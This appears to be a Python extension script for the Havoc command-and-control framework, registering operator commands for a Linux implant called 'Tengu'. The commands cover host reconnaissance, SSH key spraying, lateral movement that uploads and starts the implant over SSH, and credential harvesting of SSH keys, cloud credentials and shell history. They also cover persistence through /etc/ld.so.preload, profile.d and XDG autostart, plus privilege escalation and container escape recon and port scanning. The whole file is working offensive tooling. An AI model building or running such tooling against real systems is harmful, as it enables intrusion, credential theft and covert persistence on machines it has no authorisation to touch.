import os, sys
from havoc import Tengu, RegisterTenguCommand

_BOF_DIR = os.path.join(sys.path[0], "ObjectFiles")


def _bof(name):
    return f"{_BOF_DIR}/{name}.x64.o"


def sa_sysinfo(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to gather system information")
    tengu.Command(taskID, f"bof {_bof('sysinfo')}")
    return taskID


def sa_who(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to list logged-in users")
    tengu.Command(taskID, f"bof {_bof('who')}")
    return taskID


def sa_lsmod(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to list loaded kernel modules")
    tengu.Command(taskID, f"bof {_bof('lsmod')}")
    return taskID


def sa_suidscan(tenguID, *params):
    tengu  = Tengu(tenguID)

    custom_path = ""
    if params:
        custom_path = params[0].strip()

    if custom_path:
        taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                    f"Tasked Tengu to scan {custom_path} for SUID/SGID binaries")
        tengu.Command(taskID, f"bof {_bof('suidscan')} str:{custom_path}")
    else:
        taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                    "Tasked Tengu to scan common paths for SUID/SGID binaries")
        tengu.Command(taskID, f"bof {_bof('suidscan')}")
    return taskID


def sa_capsdump(tenguID, *params):
    tengu  = Tengu(tenguID)

    only_nonzero = 0
    if params and params[0].strip() in ("1", "true", "yes", "nonzero", "only"):
        only_nonzero = 1

    if only_nonzero:
        taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                    "Tasked Tengu to dump capabilities (non-zero only)")
        tengu.Command(taskID, f"bof {_bof('capsdump')} int:1")
    else:
        taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                    "Tasked Tengu to dump capabilities of all processes")
        tengu.Command(taskID, f"bof {_bof('capsdump')} int:0")
    return taskID


def sa_nsdetect(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                "Tasked Tengu to detect container/namespace environment")
    tengu.Command(taskID, f"bof {_bof('nsdetect')}")
    return taskID


def sa_sshagent(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                "Tasked Tengu to enumerate SSH agent sockets")
    tengu.Command(taskID, f"bof {_bof('sshagent')}")
    return taskID


def sa_ssh_list(tenguID, *params):
    tengu  = Tengu(tenguID)
    home   = params[0].strip() if params else ""
    if home:
        taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                    f"Tasked Tengu to inventory {home}/.ssh")
        tengu.Command(taskID, f"bof {_bof('ssh-list')} str:{home}")
    else:
        taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                    "Tasked Tengu to inventory ~/.ssh")
        tengu.Command(taskID, f"bof {_bof('ssh-list')}")
    return taskID


def sa_cron_list(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK,
                                "Tasked Tengu to list cron jobs and user timers")
    tengu.Command(taskID, f"bof {_bof('cron-list')}")
    return taskID


def sa_ssh_spray(tenguID, *params):
    tengu = Tengu(tenguID)
    if not params or not params[0].strip():
        tengu.ConsoleWrite(tengu.CONSOLE_ERROR,
                           "Usage: ssh-spray <hosts> [users] [keys]")
        return ""

    targets = params[0].strip()
    users   = params[1].strip() if len(params) > 1 else ""
    keys    = params[2].strip() if len(params) > 2 else ""

    taskID = tengu.ConsoleWrite(
        tengu.CONSOLE_TASK,
        f"Tasked Tengu to SSH spray {targets} (hits only, no new session)",
    )

    cmd = f"bof {_bof('ssh-spray')} str:{targets}"
    if users:
        cmd += f" str:{users}"
    if keys:
        cmd += f" str:{keys}"
    tengu.Command(taskID, cmd)
    return taskID


def _persist_bof(tenguID, bof_name, task_msg, params):
    tengu = Tengu(tenguID)
    if not params or not params[0].strip():
        tengu.ConsoleWrite(tengu.CONSOLE_ERROR, task_msg)
        return ""
    cmd = f"bof {_bof(bof_name)} str:{params[0].strip()}"
    if len(params) > 1 and params[1].strip():
        cmd += f" str:{params[1].strip()}"
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, f"Tasked Tengu {bof_name}")
    tengu.Command(taskID, cmd)
    return taskID


def sa_persist_ldpreload(tenguID, *params):
    return _persist_bof(
        tenguID,
        "persist-ldpreload",
        "Usage: persist-ldpreload <path/to.so>",
        params,
    )


def sa_persist_profiled(tenguID, *params):
    return _persist_bof(
        tenguID,
        "persist-profiled",
        "Usage: persist-profiled </path/payload> [scriptname.sh]",
        params,
    )


def sa_persist_xdg(tenguID, *params):
    return _persist_bof(
        tenguID,
        "persist-xdg",
        "Usage: persist-xdg </path/payload|command> [name.desktop]",
        params,
    )


def sa_netstat(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to list network connections (BOF)")
    tengu.Command(taskID, f"bof {_bof('netstat')}")
    return taskID


def sa_arp(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to list ARP table (BOF)")
    tengu.Command(taskID, f"bof {_bof('arp')}")
    return taskID


def sa_route(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to list routing table (BOF)")
    tengu.Command(taskID, f"bof {_bof('route')}")
    return taskID


def sa_ifconfig(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu to list interfaces (BOF)")
    tengu.Command(taskID, f"bof {_bof('ifconfig')}")
    return taskID


def sa_escape_vectors(tenguID, *params):
    tengu = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(
        tengu.CONSOLE_TASK,
        "Tasked Tengu to enumerate generic container escape vectors",
    )
    tengu.Command(taskID, f"bof {_bof('escape-vectors')}")
    return taskID


def sa_ssh_jump(tenguID, *params):
    tengu = Tengu(tenguID)
    if not params or not params[0].strip():
        tengu.ConsoleWrite(
            tengu.CONSOLE_ERROR,
            "Usage: ssh-jump <user@host> [extra flags: -i key -a -p tengu.elf -r /tmp/.x]",
        )
        return ""
    line = "ssh-jump " + " ".join(p.strip() for p in params if p.strip())
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, f"Tasked Tengu {line}")
    tengu.Command(taskID, line)
    return taskID


# ---- command registration ----

RegisterTenguCommand(
    sa_sysinfo, "TenguSA", "sysinfo",
    "Gather system info: hostname, kernel, uptime, CPU, RAM, root status",
    0, "", ""
)

RegisterTenguCommand(
    sa_who, "TenguSA", "who",
    "List logged-in users from /var/run/utmp",
    0, "", ""
)

RegisterTenguCommand(
    sa_lsmod, "TenguSA", "lsmod",
    "List loaded kernel modules from /proc/modules",
    0, "", ""
)

RegisterTenguCommand(
    sa_suidscan, "TenguSA", "suidscan",
    "Find SUID/SGID binaries in common system paths",
    0, "[opt: path]", "/usr/bin"
)

RegisterTenguCommand(
    sa_capsdump, "TenguSA", "capsdump",
    "Dump effective capabilities of all running processes",
    0, "[opt: nonzero]", "nonzero"
)

RegisterTenguCommand(
    sa_nsdetect, "TenguSA", "nsdetect",
    "Detect Docker, Kubernetes, LXC container and namespace environment",
    0, "", ""
)

RegisterTenguCommand(
    sa_sshagent, "TenguSA", "sshagent",
    "Enumerate SSH agent sockets in /tmp and /proc/pid/environ",
    0, "", ""
)

RegisterTenguCommand(
    sa_ssh_list, "TenguSA", "ssh-list",
    "Inventory ~/.ssh (names, perms, authorized_keys comments, known_hosts). No private keys.",
    0, "[opt: home]", "/home/user"
)

RegisterTenguCommand(
    sa_cron_list, "TenguSA", "cron-list",
    "List user/system cron jobs and systemd user timers. Does not install persist.",
    0, "", ""
)

RegisterTenguCommand(
    sa_ssh_spray, "TenguSA", "ssh-spray",
    "Try SSH keys/users against hosts; prints [HIT] lines only. Does not register a session.",
    0, "<hosts> [users] [keys]", "10.0.0.1,10.0.0.2 root,id_rsa",
)

RegisterTenguCommand(
    sa_ssh_jump, "TenguSA", "ssh-jump",
    "Upload teamserver payload and start via SSH (new session). Requires openssh on target.",
    0, "<user@host> [-i key] [-a] [-p tengu.elf]",
    "root@10.0.0.5 -i /tmp/id_rsa -p tengu.elf",
)

RegisterTenguCommand(
    sa_persist_ldpreload, "TenguSA", "persist-ldpreload",
    "Append .so path to /etc/ld.so.preload (root). Does not build the .so.",
    0, "<path/to.so>", "/usr/local/lib/.hook.so",
)

RegisterTenguCommand(
    sa_persist_profiled, "TenguSA", "persist-profiled",
    "Install /etc/profile.d script to run payload at login (root).",
    0, "<payload> [name.sh]", "/opt/.tengu /opt-session.sh",
)

RegisterTenguCommand(
    sa_persist_xdg, "TenguSA", "persist-xdg",
    "User XDG autostart .desktop entry (~/.config/autostart).",
    0, "<exec> [file.desktop]", "/opt/.tengu",
)

RegisterTenguCommand(
    sa_escape_vectors, "TenguSA", "escape-vectors",
    "Generic escape preconditions (caps, docker.sock, cgroups). No CVE exploits.",
    0, "", "",
)

RegisterTenguCommand(
    sa_netstat, "", "netstat",
    "List TCP connections (/proc/net/tcp). Requires TenguSA BOF (not implant built-in).",
    0, "", "",
)

RegisterTenguCommand(
    sa_arp, "", "arp",
    "List ARP table (/proc/net/arp). Requires TenguSA BOF.",
    0, "", "",
)

RegisterTenguCommand(
    sa_route, "", "route",
    "List IPv4 routes (/proc/net/route). Requires TenguSA BOF.",
    0, "", "",
)

RegisterTenguCommand(
    sa_ifconfig, "", "ifconfig",
    "List interface addresses (getifaddrs). Requires TenguSA BOF.",
    0, "", "",
)

def sa_harvest(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu credential harvest (BOF)")
    tengu.Command(taskID, f"bof {_bof('harvest')}")
    return taskID


def sa_privesc(tenguID, *params):
    tengu  = Tengu(tenguID)
    taskID = tengu.ConsoleWrite(tengu.CONSOLE_TASK, "Tasked Tengu privesc recon (BOF)")
    tengu.Command(taskID, f"bof {_bof('privesc')}")
    return taskID


def sa_portscan(tenguID, *params):
    tengu  = Tengu(tenguID)
    if not params:
        raise ValueError("Usage: portscan <target> [ports] [timeout_ms]")
    target = params[0]
    ports  = params[1] if len(params) > 1 else "22,80,443,445"
    timeout = params[2] if len(params) > 2 else "800"
    taskID = tengu.ConsoleWrite(
        tengu.CONSOLE_TASK,
        f"Tasked Tengu portscan {target} ports {ports}",
    )
    tengu.Command(taskID, f"bof {_bof('portscan')} str:{target} str:{ports} int:{timeout}")
    return taskID


RegisterTenguCommand(
    sa_harvest, "", "harvest",
    "Credential harvest (SSH keys, cloud creds, history). TenguSA BOF.",
    0, "", "",
)

RegisterTenguCommand(
    sa_privesc, "", "privesc",
    "Privilege escalation recon (PATH, sudo, SUID, caps). TenguSA BOF.",
    0, "", "",
)

RegisterTenguCommand(
    sa_portscan, "", "portscan",
    "TCP connect scan (runs in BOF child). Usage: portscan <target> [ports] [timeout_ms]",
    0, "<target> [ports] [timeout_ms]", "10.0.0.0/24 22,80 800",
)
